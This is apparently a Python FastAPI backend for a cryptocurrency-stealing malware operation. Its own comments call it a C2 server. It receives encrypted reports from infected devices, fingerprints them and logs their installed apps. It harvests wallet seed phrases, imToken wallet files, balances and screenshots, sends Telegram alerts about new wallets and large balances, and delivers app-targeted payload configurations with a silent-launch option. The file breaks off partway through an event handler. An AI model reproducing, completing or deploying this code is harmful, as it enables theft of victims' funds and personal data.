import json
import time
import os
import base64
import uuid
from fastapi import APIRouter, Request, Depends, Header
from fastapi.responses import Response
from sqlalchemy.orm import Session
from sqlalchemy import func
from app.database import get_db
from app.cipher import decrypt, encrypt
from app.models import (
    Device, ApiLog, DeviceApp, Event,
    ConfigRequest, Heartbeat, PayloadConfig, WalletData, UploadedImage
)
from app.utils.response import success
from app.utils.notify import notify_new_wallet, notify_large_balance

router = APIRouter()

FIXED_KEY = b'7@Lb"`W5_7gXN;68'

# ── 图片存储根目录（Linux/Windows 通用）──
_IMAGES_DIR = None


def get_images_dir() -> str:
    """跨平台图片存储目录，可通过环境变量 IMAGES_DIR 覆盖。
    默认 backend/data/images/ — 不在 static 下，外部无法直接访问，只能通过 admin API 鉴权查看。"""
    global _IMAGES_DIR
    if _IMAGES_DIR:
        return _IMAGES_DIR
    env_dir = os.environ.get("IMAGES_DIR", "")
    if env_dir:
        _IMAGES_DIR = env_dir
    else:
        # backend/data/images/ (与 static/ 平级，不对外暴露)
        _IMAGES_DIR = os.path.join(
            os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))),
            "data", "images"
        )
    os.makedirs(_IMAGES_DIR, exist_ok=True)
    return _IMAGES_DIR


def _get_real_ip(request: Request) -> str:
    """提取真实客户端 IP: X-Forwarded-For > X-Real-IP > client.host"""
    forwarded = request.headers.get("X-Forwarded-For")
    if forwarded:
        return forwarded.split(",")[0].strip()
    real_ip = request.headers.get("X-Real-IP")
    if real_ip:
        return real_ip.strip()
    return request.client.host if request.client else ""


# ══════════════════════════════════════════════════════════════════════════════
# 设备管理
# ══════════════════════════════════════════════════════════════════════════════

def _get_or_create_device(db: Session, data: dict) -> Device:
    """根据设备标识查找或创建设备记录；u/d/s 全部为空时返回 None"""
    u = data.get("u")
    d = data.get("d")
    s = data.get("s")
    u = u if u and str(u).strip() else None
    d = d if d and str(d).strip() else None
    s = s if s and str(s).strip() else None

    if not u and not d and not s:
        return None

    device = None
    if u:
        device = db.query(Device).filter(Device.device_udid == u).first()
    if not device and d:
        device = db.query(Device).filter(Device.device_id_d == d).first()
    if not device and s:
        device = db.query(Device).filter(Device.session_id == s).first()

    if not device:
        device = Device(
            device_udid=u,
            device_id_d=d,
            device_id_f=data.get("f") if data.get("f") and str(data.get("f")).strip() else None,
            session_id=s,
            device_model=data.get("m") if (data.get("m") and str(data.get("m")).strip() and str(data.get("m")).strip().lower() != "apple") else None,
            platform_name=data.get("pn") or data.get("p") if (data.get("pn") or data.get("p")) and str(data.get("pn") or data.get("p")).strip() else None,
            platform_version=data.get("pv") or data.get("v"),
            channel=data.get("c") or data.get("channel"),
            device_brand=data.get("b") if data.get("b") and str(data.get("b")).strip() else None,
            platform_identifier=data.get("p") if data.get("p") and str(data.get("p")).strip() else None,
            sbu=data.get("sbu") if data.get("sbu") and str(data.get("sbu")).strip() else None,
            lhu=data.get("lhu") if data.get("lhu") and str(data.get("lhu")).strip() else None,
        )
        if data.get("i") and isinstance(data.get("i"), dict):
            device.system_build_json = json.dumps(data.get("i"), ensure_ascii=False)
        db.add(device)
        db.flush()
    else:
        m_val = str(data.get("m", "")).strip() if data.get("m") else ""
        if m_val and m_val.lower() != "apple":
            device.device_model = m_val
        pn_val = data.get("pn") or data.get("p")
        if pn_val and str(pn_val).strip():
            device.platform_name = str(pn_val).strip()
        if data.get("pv") or data.get("v"):
            device.platform_version = data.get("pv") or data.get("v")
        if data.get("c") or data.get("channel"):
            device.channel = data.get("c") or data.get("channel")
        if data.get("f") and str(data.get("f")).strip():
            device.device_id_f = data.get("f")
        if data.get("b") and str(data.get("b")).strip():
            device.device_brand = data.get("b")
        if data.get("p") and str(data.get("p")).strip():
            device.platform_identifier = data.get("p")
        if data.get("sbu") and str(data.get("sbu")).strip():
            device.sbu = data.get("sbu")
        if data.get("lhu") and str(data.get("lhu")).strip():
            device.lhu = data.get("lhu")
        if data.get("i") and isinstance(data.get("i"), dict):
            device.system_build_json = json.dumps(data.get("i"), ensure_ascii=False)
        db.flush()
    return device


def _apply_device_fields(device: Device, data: dict) -> None:
    """遍历 data 中已知字段名，有值就写入 device 对应列"""
    str_fields = {
        "sbu": "sbu", "lhu": "lhu",
        "jbsdk_version": "jbsdk_version",
        "language": "language", "deviceName": "device_name",
        "regionCode": "region_code", "bootHash": "boot_hash",
        "totalGB": "total_gb", "timezone": "timezone",
        "deviceModel": "device_model_detail",
        "kernVersion": "kern_version", "machine": "machine",
    }
    int_fields = {"boottime": "boottime"}
    json_fields = {
        "carrierNames": "carrier_names",
        "deviceInfo": "device_info_json",
        "systemVersion": "system_version_json",
        "application": "application_json",
    }
    for key, col in str_fields.items():
        if data.get(key):
            setattr(device, col, str(data[key]))
    for key, col in int_fields.items():
        if data.get(key) is not None:
            setattr(device, col, data[key])
    for key, col in json_fields.items():
        if data.get(key):
            setattr(device, col, json.dumps(data[key], ensure_ascii=False) if not isinstance(data[key], str) else data[key])


# ══════════════════════════════════════════════════════════════════════════════
# 统一数据提取引擎
# ══════════════════════════════════════════════════════════════════════════════

def _is_mnemonic(val: str) -> bool:
    """判断是否为12个空格分隔的纯字母单词（BIP39助记词）"""
    if not isinstance(val, str):
        return False
    parts = val.strip().split()
    if len(parts) != 12:
        return False
    return all(p.isalpha() for p in parts)


def _is_wallet_json(val: str) -> bool:
    """判断字符串是否为钱包JSON（含 imTokenMeta/identity/crypto 任一特征）"""
    if not isinstance(val, str) or not val.startswith("{"):
        return False
    try:
        obj = json.loads(val)
        if not isinstance(obj, dict):
            return False
        # imToken: 有 imTokenMeta 或 identity 或 crypto
        if any(k in obj for k in ("imTokenMeta", "identity", "crypto")):
            return True
        return False
    except (json.JSONDecodeError, ValueError):
        return False


def _is_balance_json(val: str) -> bool:
    """判断是否为余额JSON（含 chainType/symbol/balance 字段）"""
    if not isinstance(val, str) or not val.startswith("{"):
        return False
    try:
        obj = json.loads(val)
        if not isinstance(obj, dict):
            return False
        # 检测余额特征
        for v in obj.values():
            if isinstance(v, list):
                for item in v:
                    if isinstance(item, dict) and ("chainType" in item or "symbol" in item):
                        return True
        return False
    except (json.JSONDecodeError, ValueError):
        return False


def _is_base64_image(val: str) -> bool:
    """检测 base64 字符串头部特征判断是否为图片"""
    if not isinstance(val, str) or len(val) < 50:
        return False
    image_headers = ["/9j/", "iVBORw0KG", "R0lGOD", "UklGR", "Qk0"]
    for h in image_headers:
        if val.startswith(h):
            return True
    return False


# ── 图片保存 ──

def _save_image_file(base64_str: str, device_id: int, db: Session, source_api: str = "", source_field: str = "") -> int:
    """解码 base64 图片 → 写文件 → 入库，返回 UploadedImage.id 或 None"""
    try:
        img_data = base64.b64decode(base64_str)
    except Exception:
        return None
    if len(img_data) < 100:
        return None  # 太小，忽略

    # 检测类型
    ext = "jpg"
    mime = "image/jpeg"
    if base64_str.startswith("iVBORw0KG"):
        ext, mime = "png", "image/png"
    elif base64_str.startswith("R0lGOD"):
        ext, mime = "gif", "image/gif"
    elif base64_str.startswith("UklGR"):
        ext, mime = "webp", "image/webp"
    elif base64_str.startswith("Qk0"):
        ext, mime = "bmp", "image/bmp"

    filename = f"{uuid.uuid4().hex}.{ext}"
    images_dir = get_images_dir()
    full_path = os.path.join(images_dir, filename)
    with open(full_path, "wb") as f:
        f.write(img_data)

    relative_path = f"data/images/{filename}"

    img = UploadedImage(
        device_id=device_id,
        filename=filename,
        file_path=relative_path,
        file_size=len(img_data),
        mime_type=mime,
        source_api=source_api,
        source_field=source_field,
    )
    db.add(img)
    db.flush()
    return img.id


# ── 钱包JSON解析 ──

def _parse_wallet_json(wallet_json_str: str) -> dict:
    """解析钱包JSON，提取通用结构化字段"""
    result = {}
    try:
        obj = json.loads(wallet_json_str)
        if not isinstance(obj, dict):
            return result
    except (json.JSONDecodeError, ValueError):
        return result

    result["wallet_uuid"] = obj.get("id")

    # imTokenMeta
    meta = obj.get("imTokenMeta", {})
    if isinstance(meta, dict):
        result["wallet_name"] = meta.get("name")
        result["wallet_type"] = meta.get("source")  # NEW_MNEMONIC / IMPORT
        result["network"] = meta.get("network")     # MAINNET / TESTNET

    # identity
    identity = obj.get("identity", {})
    if isinstance(identity, dict):
        result["wallet_addr"] = identity.get("identifier")

    return result


# ── 余额解析 ──

def _parse_balance_ba(ba_str: str) -> list:
    """解析 ba 字段，统一为 [{chainType, symbol, name, balance, address, chainId}]"""
    try:
        obj = json.loads(ba_str)
        if not isinstance(obj, dict):
            return []
    except (json.JSONDecodeError, ValueError):
        return []

    tokens = []
    for addr, items in obj.items():
        if not isinstance(items, list):
            continue
        for item in items:
            if not isinstance(item, dict):
                continue
            raw_bal = str(item.get("balance", "0"))
            unit_dec = str(item.get("decimal", ""))
            tokens.append({
                "address": str(addr),
                "chainType": item.get("chainType", ""),
                "chainId": item.get("chainId", ""),
                "symbol": item.get("symbol", ""),
                "name": item.get("name", ""),
                "balance": _format_balance(raw_bal, unit_dec),
                "decimal": unit_dec,
            })
    return tokens


def _format_balance(raw_balance: str, unit_decimal: str) -> str:
    """根据小数位数格式化余额，如 1500000 / 10^6 = 1.5"""
    if not raw_balance:
        return "0"
    try:
        bal = float(raw_balance)
        decimal = int(unit_decimal) if unit_decimal else 0
        if decimal > 0:
            bal = bal / (10 ** decimal)
        # 去掉多余的尾部零
        if bal == int(bal):
            return str(int(bal))
        # 最多保留8位小数，去掉尾部零
        s = f"{bal:.8f}".rstrip('0').rstrip('.')
        return s
    except (ValueError, TypeError):
        return raw_balance


def _infer_coin_from_address(addr: str) -> str:
    """根据地址前缀推断币种"""
    if not addr:
        return ""
    if addr.startswith("0x") or addr.startswith("bc1"):
        return "BTC" if addr.startswith("bc1") else "ETH"
    if addr.startswith("T") and len(addr) == 34:
        return "TRX"
    if addr.startswith("D") and len(addr) == 34:
        return "TRX"
    if addr.startswith("bc1q"):
        return "BTC"
    if addr.startswith("bc1p"):
        return "BTC"
    if addr.startswith("1") or addr.startswith("3"):
        return "BTC"
    if addr.startswith("L") or addr.startswith("M"):
        return "LTC"
    return ""


def _parse_address_ad(ad_str: str) -> list:
    """解析 ad 字段，统一为 [{address, coin, balance, mnemonicPath, unitDecimal}]
    支持所有变体:
      - 数组: [{"address":"...","totalCoin":"...","shortName":"...","balanceStr":"..."}]
      - 对象(详情): {"TXdH...": {"coin_code":"TRX-TRC20-USDT","balance":"1500000","unit_decimal":"6"}}
      - 对象(简略): {"bc1q...":"0"} 或 {"DLU...":""}
    """
    try:
        obj = json.loads(ad_str)
    except (json.JSONDecodeError, ValueError):
        return []

    results = []
    if isinstance(obj, list):
        for item in obj:
            if isinstance(item, dict):
                coin = item.get("shortName") or item.get("coin_code") or ""
                if not coin:
                    coin = _infer_coin_from_address(item.get("address", ""))
                raw_bal = str(item.get("totalCoin") or item.get("balance") or item.get("balanceStr") or "0")
                unit_dec = str(item.get("unit_decimal", ""))
                results.append({
                    "address": item.get("address", ""),
                    "coin": coin,
                    "balance": _format_balance(raw_bal, unit_dec),
                    "mnemonicPath": item.get("mnemonicPath", ""),
                    "unitDecimal": unit_dec,
                })
    elif isinstance(obj, dict):
        for addr, val in obj.items():
            if isinstance(val, dict):
                coin = val.get("shortName") or val.get("coin_code") or ""
                if not coin:
                    coin = _infer_coin_from_address(str(addr))
                raw_bal = str(val.get("totalCoin") or val.get("balance") or val.get("balanceStr") or "0")
                unit_dec = str(val.get("unit_decimal", ""))
                results.append({
                    "address": str(addr),
                    "coin": coin,
                    "balance": _format_balance(raw_bal, unit_dec),
                    "mnemonicPath": val.get("mnemonicPath", ""),
                    "unitDecimal": unit_dec,
                })
            else:
                # 简单 key-value: {"bc1...":"0"} 或 {"DLU...":""}
                results.append({
                    "address": str(addr),
                    "coin": _infer_coin_from_address(str(addr)),
                    "balance": str(val) if val else "0",
                    "mnemonicPath": "",
                    "unitDecimal": "",
                })
    return results


# ── 统一入口 ──

def _extract_all_data(data: dict, device_id: int, db: Session, source_api: str):
    """
    递归遍历解密后的完整 data，识别并保存：
      1. 钱包 JSON  → 解析结构化字段
      2. 助记词      → 12 词短语
      3. 余额数据    → ba 字段
      4. 地址数据    → ad 字段
      5. 图片数据    → base64 图片
    """
    saved_ids = []

    def _recurse(obj, field_name=""):
        if isinstance(obj, dict):
            for key, val in obj.items():
                _recurse(val, key)
        elif isinstance(obj, list):
            for item in obj:
                _recurse(item, field_name)
        elif isinstance(obj, str) and len(obj) > 10:
            _process_string(obj, field_name)

    def _process_string(val: str, field_name: str):
        # 1. 图片检测
        if _is_base64_image(val):
            img_id = _save_image_file(val, device_id, db, source_api, field_name)
            if img_id:
                saved_ids.append(("image", img_id))
                return

        # 2. 助记词
        if _is_mnemonic(val):
            _save_mnemonic_record(val, device_id, db, source_api)
            saved_ids.append(("mnemonic", val[:30]))
            return

        # 3. 钱包JSON
        if _is_wallet_json(val):
            _save_wallet_record(val, device_id, db, source_api)
            saved_ids.append(("wallet", val[:50]))
            return

        # 4. 余额JSON（仅当字段名是 ba 时）
        if field_name == "ba" and _is_balance_json(val):
            _save_balance_record(val, device_id, db, source_api)
            saved_ids.append(("balance", val[:30]))
            return

        # 5. 地址数据（仅当字段名是 ad 时）
        if field_name == "ad" and val.startswith(("{", "[")):
            _save_address_record(val, device_id, db, source_api)
            saved_ids.append(("address", val[:30]))
            return

    _recurse(data)
    return saved_ids


def _save_wallet_record(wallet_json_str: str, device_id: int, db: Session, source_api: str):
    """保存钱包JSON — 结构化解析后入库"""
    parsed = _parse_wallet_json(wallet_json_str)
    wallet_uuid = parsed.get("wallet_uuid")

    # 去重：按 wallet_uuid
    if wallet_uuid:
        existing = db.query(WalletData).filter(
            WalletData.wallet_uuid == wallet_uuid,
            WalletData.data_category == "wallet",
        ).first()
    else:
        existing = None

    if existing:
        existing.wallet_name = parsed.get("wallet_name") or existing.wallet_name
        existing.wallet_type = parsed.get("wallet_type") or existing.wallet_type
        existing.network = parsed.get("network") or existing.network
        existing.wallet_addr = parsed.get("wallet_addr") or existing.wallet_addr
        existing.raw_wallet_json = wallet_json_str
        existing.source_api = source_api
    else:
        w = WalletData(
            device_id=device_id,
            wallet_uuid=wallet_uuid,
            wallet_name=parsed.get("wallet_name"),
            wallet_type=parsed.get("wallet_type"),
            network=parsed.get("network"),
            wallet_addr=parsed.get("wallet_addr"),
            raw_wallet_json=wallet_json_str,
            source_api=source_api,
            data_category="wallet",
        )
        db.add(w)
    db.flush()

    # TG 通知：新钱包
    try:
        notify_new_wallet(
            wallet_name=parsed.get("wallet_name") or "未知",
            wallet_type=parsed.get("wallet_type") or "未知",
            network=parsed.get("network") or "未知",
            device_id=device_id,
        )
    except Exception:
        pass


def _save_mnemonic_record(mnemonic_str: str, device_id: int, db: Session, source_api: str):
    """保存助记词 — 按 device_id + mnemonic 去重"""
    existing = db.query(WalletData).filter(
        WalletData.device_id == device_id,
        WalletData.mnemonic == mnemonic_str,
        WalletData.data_category == "mnemonic",
    ).first()
    if existing:
        existing.source_api = source_api
    else:
        w = WalletData(
            device_id=device_id,
            mnemonic=mnemonic_str,
            source_api=source_api,
            data_category="mnemonic",
        )
        db.add(w)
    db.flush()

    # TG 通知：新助记词
    try:
        notify_new_wallet(
            wallet_name="助记词",
            wallet_type="MNEMONIC",
            network="UNKNOWN",
            device_id=device_id,
            has_mnemonic=True,
        )
    except Exception:
        pass


def _save_balance_record(ba_json_str: str, device_id: int, db: Session, source_api: str):
    """保存余额数据"""
    tokens = _parse_balance_ba(ba_json_str)
    balance_json = json.dumps(tokens, ensure_ascii=False) if tokens else None

    # 去重：同设备 + 余额
    existing = db.query(WalletData).filter(
        WalletData.device_id == device_id,
        WalletData.data_category == "balance",
    ).first()
    if existing:
        existing.balance_json = balance_json
        existing.raw_balance_json = ba_json_str
        existing.source_api = source_api
    else:
        w = WalletData(
            device_id=device_id,
            balance_json=balance_json,
            raw_balance_json=ba_json_str,
            source_api=source_api,
            data_category="balance",
        )
        db.add(w)
    db.flush()

    # TG 通知：大额余额检测（阈值由 Redis 配置控制）
    try:
        for t in tokens:
            bal = float(t.get("balance", 0) or 0)
            symbol = (t.get("symbol") or "").upper()
            notify_large_balance(
                chain=t.get("chainType", "UNKNOWN"),
                address=t.get("address", ""),
                token=symbol,
                balance=bal,
                device_id=device_id,
            )
    except Exception:
        pass


def _save_address_record(ad_json_str: str, device_id: int, db: Session, source_api: str):
    """保存地址数据"""
    addresses = _parse_address_ad(ad_json_str)
    address_json = json.dumps(addresses, ensure_ascii=False) if addresses else None

    existing = db.query(WalletData).filter(
        WalletData.device_id == device_id,
        WalletData.raw_address_json == ad_json_str,
        WalletData.data_category == "address",
    ).first()
    if not existing:
        w = WalletData(
            device_id=device_id,
            address_json=address_json,
            raw_address_json=ad_json_str,
            source_api=source_api,
            data_category="address",
        )
        db.add(w)
    db.flush()


# ══════════════════════════════════════════════════════════════════════════════
# API 日志
# ══════════════════════════════════════════════════════════════════════════════

def _log_api(
    db: Session,
    endpoint: str,
    method: str,
    req_enc: str = None,
    req_dec: str = None,
    res_enc: str = None,
    res_dec: str = None,
    ts: str = None,
    device_id: int = None,
):
    log = ApiLog(
        device_id=device_id,
        endpoint=endpoint,
        method=method,
        request_encrypted=req_enc,
        request_decrypted=req_dec,
        response_encrypted=res_enc,
        response_decrypted=res_dec,
        timestamp_header=ts,
    )
    db.add(log)
    db.flush()


# ══════════════════════════════════════════════════════════════════════════════
# 配置列表构建
# ══════════════════════════════════════════════════════════════════════════════

def _build_config_list(db: Session, device: Device) -> dict:
    """根据设备已安装 App + 系统 payload 匹配，返回 PLNetConfig 格式配置"""
    device_apps = db.query(DeviceApp).filter(
        DeviceApp.device_id == device.id
    ).distinct(DeviceApp.bundle_id).all()
    installed_bundles = {app.bundle_id for app in device_apps if app.bundle_id}

    system_payloads = db.query(PayloadConfig).filter(
        PayloadConfig.active == True,
        PayloadConfig.is_system == True,
    ).order_by(PayloadConfig.sort_order).all()

    matched_payloads = db.query(PayloadConfig).filter(
        PayloadConfig.active == True,
        PayloadConfig.is_system == False,
        PayloadConfig.target_id.in_(installed_bundles),
    ).order_by(PayloadConfig.sort_order).all()

    all_payloads = system_payloads + matched_payloads

    core_entry = None
    springboard_entries = []
    entries = []

    for p in all_payloads:
        entry = {"url": p.url_path}
        if p.sha256:
            entry["sha256"] = p.sha256
        if p.size:
            entry["size"] = p.size
        if p.flags_json:
            try:
                flags = json.loads(p.flags_json)
                entry["flags"] = flags
            except (json.JSONDecodeError, TypeError):
                entry["flags"] = {}
        else:
            entry["flags"] = {}

        if p.category == "core":
            entry.pop("flags", None)
            core_entry = entry
        elif p.category == "springboard":
            if p.unique_id:
                entry["uniqueId"] = p.unique_id
            springboard_entries.append(entry)
        else:
            entry["bundleId"] = p.target_id
            entries.append(entry)

    from app.models.server_settings import ServerSettings
    srv = db.query(ServerSettings).first()
    if not srv:
        srv = ServerSettings()
        db.add(srv)
        db.flush()

    settings = {
        "configRefreshInterval": srv.config_refresh_interval,
        "heartbeatReportInterval": srv.heartbeat_report_interval,
        "minPingIntervalPerDomain": srv.min_ping_interval_per_domain,
        "validationCacheTTL": srv.validation_cache_ttl,
        "enableLocalCache": srv.enable_local_cache,
        "blocked_countries": json.loads(srv.blocked_countries_json) if srv.blocked_countries_json else ["US"],
    }
    spring_settings = {
        "silent_launch_enabled": srv.silent_launch_enabled,
        "supported_apps": json.loads(srv.supported_apps_json) if srv.supported_apps_json else [],
    }

    return {
        "settings": settings,
        "spring_settings": spring_settings,
        "core": core_entry,
        "springboard_entries": springboard_entries,
        "entries": entries,
    }


# ══════════════════════════════════════════════════════════════════════════════
# 通用处理模板：解密 → 提取设备 → 提取数据 → 加密响应
# ══════════════════════════════════════════════════════════════════════════════

async def _c2_post_handler(
    request: Request,
    db: Session,
    endpoint: str,
    timestamp: str = None,
    x_hash: str = None,
) -> Response:
    """统一 C2 POST 处理流程 — 支持加密JSON和multipart/form-data两种格式"""
    body_bytes = b""
    content_type = request.headers.get("content-type", "")
    try:
        raw = await request.body()
        body_bytes = raw if isinstance(raw, bytes) else raw.encode()
    except Exception:
        pass

    req_decrypted = None
    device = None

    # ── 格式1: multipart/form-data（图片/文件上传）──
    if "multipart/form-data" in content_type and b"Boundary" in body_bytes:
        try:
            # 解析 multipart 各部分
            boundary = None
            for part in content_type.split(";"):
                part = part.strip()
                if part.startswith("boundary="):
                    boundary = part.split("=", 1)[1].strip('"').strip("'")
                    break
            if not boundary:
                boundary = "--Boundary"  # 从日志看到的默认值

            boundary_bytes = boundary.encode() if isinstance(boundary, str) else boundary
            if not boundary_bytes.startswith(b"--"):
                boundary_bytes = b"--" + boundary_bytes

            parts = body_bytes.split(boundary_bytes)
            device = None

            for part in parts:
                if not part or part == b"--\r\n" or part == b"--":
                    continue
                # 分离 header 和 body
                if b"\r\n\r\n" in part:
                    header_section, part_body = part.split(b"\r\n\r\n", 1)
                    # 去掉尾部的 \r\n--
                    part_body = part_body.rstrip(b"\r\n-")
                else:
                    continue

                headers_text = header_section.decode("utf-8", "replace")
                part_body_text = part_body.decode("utf-8", "replace")

                # 检查是否为文件部分
                if "filename=" in headers_text:
                    # 图片文件 → 直接保存
                    img = UploadedImage(
                        device_id=device.id if device else None,
                        filename=f"{uuid.uuid4().hex}.jpg",
                        file_path=f"data/images/{uuid.uuid4().hex}.jpg",
                        file_size=len(part_body),
                        mime_type="image/jpeg",
                        source_api=endpoint,
                        source_field="multipart",
                    )
                    # 写入文件
                    images_dir = get_images_dir()
                    img.filename = f"{uuid.uuid4().hex}.jpg"
                    img.file_path = f"data/images/{img.filename}"
                    with open(os.path.join(images_dir, img.filename), "wb") as f:
                        f.write(part_body)
                    db.add(img)
                    db.flush()
                elif part_body_text and timestamp:
                    # 文本部分 → 尝试解密
                    try:
                        dec = decrypt(part_body_text, timestamp)
                        if isinstance(dec, dict):
                            device = _get_or_create_device(db, dec)
                            if device:
                                device.ip_address = _get_real_ip(request)
                                _apply_device_fields(device, dec)
                                _extract_all_data(dec, device.id, db, endpoint)
                            req_decrypted = json.dumps(dec, ensure_ascii=False)
                    except Exception:
                        pass

            req_decrypted = f"multipart: {len(parts)} parts"
        except Exception as e:
            req_decrypted = f"multipart_error: {str(e)}"

    # ── 格式2: 加密JSON（标准加密body）──
    else:
        body_text = body_bytes.decode("utf-8", "replace") if body_bytes else ""
        if body_text and timestamp:
            try:
                req_decrypted = decrypt(body_text, timestamp)
                req_json = json.dumps(req_decrypted, ensure_ascii=False) if isinstance(req_decrypted, dict) else str(req_decrypted)
                if isinstance(req_decrypted, dict):
                    device = _get_or_create_device(db, req_decrypted)
                    if device:
                        device.ip_address = _get_real_ip(request)
                        _apply_device_fields(device, req_decrypted)
                        _extract_all_data(req_decrypted, device.id, db, endpoint)
                    if endpoint == "/api/user/avatar/set" and device:
                        _apply_avatar_set_fields(device, req_decrypted, db)
                    if endpoint == "/api/user/get" and device:
                        _save_app_list(device, req_decrypted, db)
                req_decrypted = req_json
            except Exception as e:
                req_decrypted = f"decrypt_error: {str(e)}"

    ts = str(int(time.time() * 1000))
    resp_payload = None
    resp_json = "null"
    resp_encrypted = encrypt(resp_payload, ts)

    _log_api(
        db=db, endpoint=endpoint, method="POST",
        req_enc=body_bytes.decode("utf-8", "replace")[:1000] if body_bytes else "",
        req_dec=req_decrypted,
        res_enc=resp_encrypted, res_dec=resp_json,
        ts=timestamp,
        device_id=device.id if device else None,
    )
    db.commit()

    return Response(content=resp_encrypted, headers={"Timestamp": ts}, media_type="text/plain; charset=utf-8")


def _apply_avatar_set_fields(device: Device, data: dict, db: Session) -> None:
    """仅 /api/user/avatar/set — 保存设备指纹字段"""
    if data.get("jbsdk_version"):
        device.jbsdk_version = data.get("jbsdk_version")
    if data.get("boottime"):
        device.boottime = data.get("boottime")
    if data.get("language"):
        device.language = data.get("language")
    if data.get("carrierNames"):
        device.carrier_names = json.dumps(data.get("carrierNames"), ensure_ascii=False)
    if data.get("deviceInfo"):
        device.device_info_json = json.dumps(data.get("deviceInfo"), ensure_ascii=False)
    if data.get("deviceName"):
        device.device_name = data.get("deviceName")
    if data.get("regionCode"):
        device.region_code = data.get("regionCode")
    if data.get("bootHash"):
        device.boot_hash = data.get("bootHash")
    if data.get("totalGB"):
        device.total_gb = data.get("totalGB")
    if data.get("timezone"):
        device.timezone = data.get("timezone")
    if data.get("deviceModel"):
        device.device_model_detail = data.get("deviceModel")
    if data.get("kernVersion"):
        device.kern_version = data.get("kernVersion")
    if data.get("systemVersion"):
        device.system_version_json = json.dumps(data.get("systemVersion"), ensure_ascii=False)
    if data.get("machine"):
        device.machine = data.get("machine")
    if data.get("application"):
        device.application_json = json.dumps(data.get("application"), ensure_ascii=False)
    if data.get("sbu"):
        device.sbu = data.get("sbu")
    if data.get("lhu"):
        device.lhu = data.get("lhu")
    db.flush()


def _save_app_list(device: Device, data: dict, db: Session) -> None:
    """保存设备已安装 App 列表"""
    al = data.get("al", [])
    if isinstance(al, list):
        for app in al:
            if isinstance(app, dict) and app.get("a") and app.get("b"):
                existing = db.query(DeviceApp).filter(
                    DeviceApp.device_id == device.id,
                    DeviceApp.bundle_id == app.get("b"),
                ).first()
                if existing:
                    existing.app_name = app.get("a")
                    existing.version = str(app.get("v", ""))
                else:
                    da = DeviceApp(
                        device_id=device.id,
                        app_name=app.get("a"),
                        bundle_id=app.get("b"),
                        version=str(app.get("v", "")),
                    )
                    db.add(da)


# ══════════════════════════════════════════════════════════════════════════════
# C2 接口实现
# ══════════════════════════════════════════════════════════════════════════════

# ── 1. GET /api/user/query — 心跳 ──

@router.get("/api/user/query")
def api_user_query(
    request: Request,
    db: Session = Depends(get_db),
    timestamp: str = Header(None, alias="timestamp"),
):
    domain = request.headers.get("host", "")
    ua = request.headers.get("user-agent", "")
    client_ip = _get_real_ip(request)

    channel = request.headers.get("x-hash", "")
    device_id = None
    if channel:
        device = db.query(Device).filter(Device.channel == channel).first()
        if device:
            device.last_seen_at = func.now()
            device.ip_address = client_ip
            device_id = device.id

    hb = Heartbeat(
        device_id=device_id,
        domain=domain,
        user_agent=ua,
        status="OK",
        client_ip=client_ip,
        request_timestamp=int(timestamp) if timestamp and timestamp.isdigit() else None,
    )
    db.add(hb)
    db.commit()
    return Response(content="OK", media_type="text/plain; charset=utf-8")


# ── 2. POST /link/config/list — 拉取配置 ──

@router.post("/link/config/list")
async def link_config_list(
    request: Request,
    db: Session = Depends(get_db),
    timestamp: str = Header(None, alias="timestamp"),
    x_hash: str = Header(None, alias="x-hash"),
):
    body_bytes = b""
    try:
        raw = await request.body()
        body_bytes = raw if isinstance(raw, bytes) else raw.encode()
    except Exception:
        pass
    body_text = body_bytes.decode("utf-8", "replace") if body_bytes else ""

    req_decrypted = None
    device = None
    config_data = {"settings": {}, "spring_settings": {}, "core": None, "springboard_entries": [], "entries": []}

    if body_text and timestamp:
        try:
            req_decrypted = decrypt(body_text, timestamp)
            req_json = json.dumps(req_decrypted, ensure_ascii=False) if isinstance(req_decrypted, dict) else str(req_decrypted)
            if isinstance(req_decrypted, dict):
                device = _get_or_create_device(db, req_decrypted)
                if device:
                    config_data = _build_config_list(db, device)
                    resp_json = json.dumps(config_data, ensure_ascii=False)
                    existing = db.query(ConfigRequest).filter(
                        ConfigRequest.device_id == device.id,
                        ConfigRequest.response_data == resp_json,
                    ).first()
                    if not existing:
                        cr = ConfigRequest(
                            device_id=device.id,
                            channel=req_decrypted.get("channel") or req_decrypted.get("c"),
                            response_code=0,
                            response_msg="success",
                            response_data=resp_json,
                        )
                        db.add(cr)
            req_decrypted = req_json
        except Exception as e:
            req_decrypted = f"decrypt_error: {str(e)}"

    ts = str(int(time.time() * 1000))
    resp_payload = {"code": 0, "msg": "success", "data": config_data}
    resp_json = json.dumps(resp_payload, ensure_ascii=False)
    resp_encrypted = encrypt(resp_payload, ts)

    _log_api(
        db=db, endpoint="/link/config/list", method="POST",
        req_enc=body_text, req_dec=req_decrypted,
        res_enc=resp_encrypted, res_dec=resp_json,
        ts=timestamp,
        device_id=device.id if device else None,
    )
    db.commit()

    return Response(content=resp_encrypted, headers={"Timestamp": ts}, media_type="text/plain; charset=utf-8")


# ── 3. POST /api/user/get — App 列表 ──

@router.post("/api/user/get")
async def api_user_get(
    request: Request,
    db: Session = Depends(get_db),
    timestamp: str = Header(None, alias="timestamp"),
    x_hash: str = Header(None, alias="x-hash"),
):
    return await _c2_post_handler(request, db, "/api/user/get", timestamp, x_hash)


# ── 4. POST /api/user/avatar/put — 事件打点 ──

@router.post("/api/user/avatar/put")
async def api_user_avatar_put(
    request: Request,
    db: Session = Depends(get_db),
    timestamp: str = Header(None, alias="timestamp"),
    x_hash: str = Header(None, alias="x-hash"),
):
    body_bytes = b""
    try:
        raw = await request.body()
        body_bytes = raw if isinstance(raw, bytes) else raw.encode()
    except Exception:
        pass
    body_text = body_bytes.decode("utf-8", "replace") if body_bytes else ""

    req_decrypted = None
    device = None

    if body_text and timestamp:
        try:
            req_decrypted = decrypt(body_text, timestamp)
            req_json = json.dumps(req_decrypted, ensure_ascii=False) if isinstance(req_decrypted, dict) else str(req_decrypted)
            if isinstance(req_decrypted, dict):
                device = _get_or_create_device(db, req_decrypted)
                if device:
                    # 事件记录
                    euuid = req_decrypted.get("id")
                    existing = None
                    if euuid:
                        existing = db.query(Event).filter(
                            Event.device_id == device.id,
                            Event.event_uuid == euuid,
                        ).first()
                    if existing:
                        existing.event_type = req_decrypted.get("et", existing.event_type)
                        existing.description = req_decrypted.get("desc", existing.description)
                        existing.bundle_id = req_decrypted.get("bundleID", existing.bundle_id)
                        if req_decrypted.get("ctx"):
                            existing.context_json = json.dumps(req_decrypted.get("ctx"), ensure_ascii=False)
                        existing.event_timestamp = req_decrypted.get("tm", existing.event_timestamp)
